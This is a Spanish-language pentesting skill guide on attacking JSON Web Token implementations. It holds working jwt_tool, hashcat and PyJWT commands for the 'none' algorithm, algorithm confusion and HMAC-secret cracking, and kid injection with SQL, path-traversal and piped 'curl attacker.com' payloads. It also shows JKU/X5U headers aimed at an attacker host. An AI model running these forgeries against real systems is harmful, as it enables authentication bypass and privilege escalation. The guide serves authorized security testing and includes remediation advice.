---
name: pruebas-de-vulnerabilidades-en-json-web-token
description: Prueba implementaciones JWT en busca de confusión de algoritmos, omisión
  por algoritmo "none", inyección de parámetros kid/jku y explotación de secretos débiles
  usando jwt_tool y la extensión JWT Editor de Burp Suite, con el objetivo de lograr
  omisión de autenticación y escalada de privilegios. Úselo al evaluar la gestión de
  sesiones/autenticación basada en JWT, manejo de tokens OAuth2/OIDC o sistemas SSO.
domain: cybersecurity
subdomain: web-application-security
tags:
- jwt
- json-web-token
- confusion-de-algoritmos
- omision-de-autenticacion
- falsificacion-de-tokens
- inyeccion-kid
- ataque-jku
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1068
---

# Pruebas de vulnerabilidades en JSON Web Token

## Cuándo utilizar
- Al probar aplicaciones que usan JWT para autenticación y gestión de sesiones
- Durante evaluaciones de seguridad de APIs donde los JWT se usan para autorización
- Al evaluar implementaciones de OAuth 2.0 u OpenID Connect que utilizan JWT
- Durante pruebas de penetración de sistemas de inicio de sesión único (SSO)
- Al auditar configuraciones de bibliotecas JWT en busca de vulnerabilidades conocidas

## Requisitos previos
- jwt_tool (kit de explotación JWT en Python)
- Burp Suite con la extensión JWT Editor
- jwt.io para decodificar e inspeccionar la estructura JWT
- Comprensión de la estructura JWT (`header.payload.signature`) y algoritmos (HS256, RS256)
- hashcat o john para fuerza bruta de secretos JWT débiles
- Biblioteca Python PyJWT para scripts personalizados de falsificación de JWT
- Acceso a la aplicación que utiliza autenticación basada en JWT

> **Aviso legal:** Esta habilidad es solo para pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no sean de su propiedad o sin permiso por escrito para probar es ilegal y puede violar leyes de fraude informático.

## Flujo de trabajo

### Paso 1 — Decodificar y analizar la estructura del JWT
```bash
# Install jwt_tool
pip install pyjwt
git clone https://github.com/ticarpi/jwt_tool.git

# Decode JWT without verification
python3 jwt_tool.py <JWT_TOKEN>

# Decode manually with base64
echo "<header_base64>" | base64 -d
echo "<payload_base64>" | base64 -d

# Examine JWT in jwt.io
# Check: algorithm (alg), key ID (kid), issuer (iss), audience (aud)
# Check: expiration (exp), not-before (nbf), claims (role, admin, etc.)

# Example JWT header inspection
# {"alg":"RS256","typ":"JWT","kid":"key-1"}
# Look for: alg, kid, jku, jwk, x5u, x5c headers
```

### Paso 2 — Probar omisión por algoritmo "None"
```bash
# Change algorithm to "none" and remove signature
python3 jwt_tool.py <JWT_TOKEN> -X a

# Manual none algorithm attack:
# Original header: {"alg":"HS256","typ":"JWT"}
# Modified header: {"alg":"none","typ":"JWT"}
# Encode new header, keep payload, remove signature (empty string after last dot)

# Variations to try:
# "alg": "none"
# "alg": "None"
# "alg": "NONE"
# "alg": "nOnE"

# Send forged token
curl -H "Authorization: Bearer <FORGED_TOKEN>" http://target.com/api/admin

# jwt_tool automated none attack
python3 jwt_tool.py <JWT_TOKEN> -X a -I -pc role -pv admin
```

### Paso 3 — Probar confusión de algoritmos (RS256 a HS256)
```bash
# If server uses RS256, attempt to switch to HS256 using public key as HMAC secret

# Step 1: Obtain the public key
# From JWKS endpoint
curl http://target.com/.well-known/jwks.json

# From SSL certificate
openssl s_client -connect target.com:443 </dev/null 2>/dev/null | \
  openssl x509 -pubkey -noout > public_key.pem

# Step 2: Forge token using public key as HMAC secret
python3 jwt_tool.py <JWT_TOKEN> -X k -pk public_key.pem

# Manual algorithm confusion:
# Change header from {"alg":"RS256"} to {"alg":"HS256"}
# Sign with public key using HMAC-SHA256
python3 -c "
import jwt
with open('public_key.pem', 'r') as f:
    public_key = f.read()
payload = {'sub': 'admin', 'role': 'admin', 'iat': 1700000000, 'exp': 1900000000}
token = jwt.encode(payload, public_key, algorithm='HS256')
print(token)
"
```

### Paso 4 — Probar inyección del parámetro Key ID (kid)
```bash
# SQL Injection via kid
python3 jwt_tool.py <JWT_TOKEN> -I -hc kid -hv "' UNION SELECT 'secret-key' FROM dual--" \
  -S hs256 -p "secret-key"

# Path Traversal via kid
python3 jwt_tool.py <JWT_TOKEN> -I -hc kid -hv "../../dev/null" \
  -S hs256 -p ""

# Kid pointing to empty file (sign with empty string)
python3 jwt_tool.py <JWT_TOKEN> -I -hc kid -hv "/dev/null" -S hs256 -p ""

# SSRF via kid (if kid fetches remote key)
python3 jwt_tool.py <JWT_TOKEN> -I -hc kid -hv "http://attacker.com/key"

# Command injection via kid (rare but possible)
python3 jwt_tool.py <JWT_TOKEN> -I -hc kid -hv "key1|curl attacker.com"
```

### Paso 5 — Probar inyección de encabezados JKU/X5U
```bash
# JKU (JSON Web Key Set URL) injection
# Point jku to attacker-controlled JWKS
# Step 1: Generate key pair
python3 jwt_tool.py <JWT_TOKEN> -X s

# Step 2: Host JWKS on attacker server
# jwt_tool generates jwks.json - host it at http://attacker.com/.well-known/jwks.json

# Step 3: Modify JWT header to point to attacker JWKS
python3 jwt_tool.py <JWT_TOKEN> -X s -ju "http://attacker.com/.well-known/jwks.json"

# X5U (X.509 certificate URL) injection
# Similar to JKU but using X.509 certificate chain
python3 jwt_tool.py <JWT_TOKEN> -I -hc x5u -hv "http://attacker.com/cert.pem"

# Embedded JWK attack (inject key in JWT header itself)
python3 jwt_tool.py <JWT_TOKEN> -X i
```

### Paso 6 — Fuerza bruta de secretos JWT débiles
```bash
# Brute-force HMAC secret with hashcat
hashcat -a 0 -m 16500 <JWT_TOKEN> /usr/share/wordlists/rockyou.txt

# Using jwt_tool wordlist attack
python3 jwt_tool.py <JWT_TOKEN> -C -d /usr/share/wordlists/rockyou.txt

# Using john the ripper
echo "<JWT_TOKEN>" > jwt.txt
john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256

# Common weak secrets to try:
# secret, password, 123456, admin, test, key, jwt_secret
# Also try: application name, company name, domain name

# Once secret is found, forge arbitrary tokens
python3 jwt_tool.py <JWT_TOKEN> -S hs256 -p "discovered_secret" \
  -I -pc role -pv admin -pc sub -pv "admin@target.com"
```

## Conceptos clave

| Concepto | Descripción |
|----------|-------------|
| Confusión de algoritmos | Cambiar de asimétrico (RS256) a simétrico (HS256) usando la clave pública como secreto |
| Algoritmo None | Establecer `alg` en `"none"` para crear tokens sin firmar aceptados por servidores mal configurados |
| Inyección Kid | Explotar el parámetro de encabezado Key ID para SQLi, path traversal o SSRF |
| Inyección JKU/X5U | Apuntar las URL de origen de claves a servidores controlados por el atacante para sustitución de claves |
| Secreto débil | Secretos HMAC que pueden descifrarse por fuerza bruta mediante ataques de diccionario |
| Manipulación de reclamos | Modificar reclamos de la carga útil (role, sub, admin) tras omitir la verificación de firma |
| Repetición de token | Reutilizar JWT válidos después de que la sesión prevista debió expirar |

## Herramientas y sistemas

| Herramienta | Propósito |
|-------------|-----------|
| jwt_tool | Kit integral de pruebas y explotación JWT |
| JWT Editor (Burp) | Extensión de Burp Suite para manipulación JWT y automatización de ataques |
| hashcat | Fuerza bruta acelerada por GPU para secretos JWT (modo 16500) |
| john the ripper | Descifrado de secretos JWT basado en CPU |
| jwt.io | Decodificador y depurador JWT en línea para inspección |
| PyJWT | Biblioteca Python para creación y verificación programática de JWT |

## Escenarios comunes

1. **Omisión por algoritmo None** — Cambiar el algoritmo JWT a `"none"`, eliminar la firma y falsificar tokens de administrador en servidores que aceptan JWT sin firmar
2. **Confusión de algoritmos RCE** — Cambiar RS256 a HS256 usando la clave pública filtrada para falsificar tokens arbitrarios y obtener acceso administrativo
3. **Inyección SQL en Kid** — Inyectar carga útil SQL en el parámetro `kid` para extraer la clave de firma de la base de datos
4. **Descifrado de secreto débil** — Aplicar fuerza bruta a secretos HMAC-SHA256 con hashcat para falsificar JWT arbitrarios de cualquier usuario
5. **Suplantación de servidor JKU** — Apuntar el encabezado JKU a un endpoint JWKS controlado por el atacante para firmar tokens con la clave privada del atacante

## Formato de salida

```
## JWT Security Assessment Report
- **Target**: http://target.com
- **JWT Algorithm**: RS256 (claimed)
- **JWKS Endpoint**: http://target.com/.well-known/jwks.json

### Findings
| # | Vulnerability | Technique | Impact | Severity |
|---|--------------|-----------|--------|----------|
| 1 | None algorithm accepted | alg: "none" | Auth bypass | Critical |
| 2 | Algorithm confusion | RS256 -> HS256 | Token forgery | Critical |
| 3 | Weak HMAC secret | Brute-force: "secret123" | Full token forgery | Critical |
| 4 | Kid path traversal | kid: "../../dev/null" | Sign with empty key | High |

### Remediation
- Enforce algorithm whitelist in JWT verification (reject "none")
- Use asymmetric algorithms (RS256/ES256) with proper key management
- Implement strong, random secrets for HMAC algorithms (256+ bits)
- Validate kid parameter against a strict allowlist
- Ignore jku/x5u headers or validate against known endpoints
- Set appropriate token expiration (exp) and implement token revocation
```
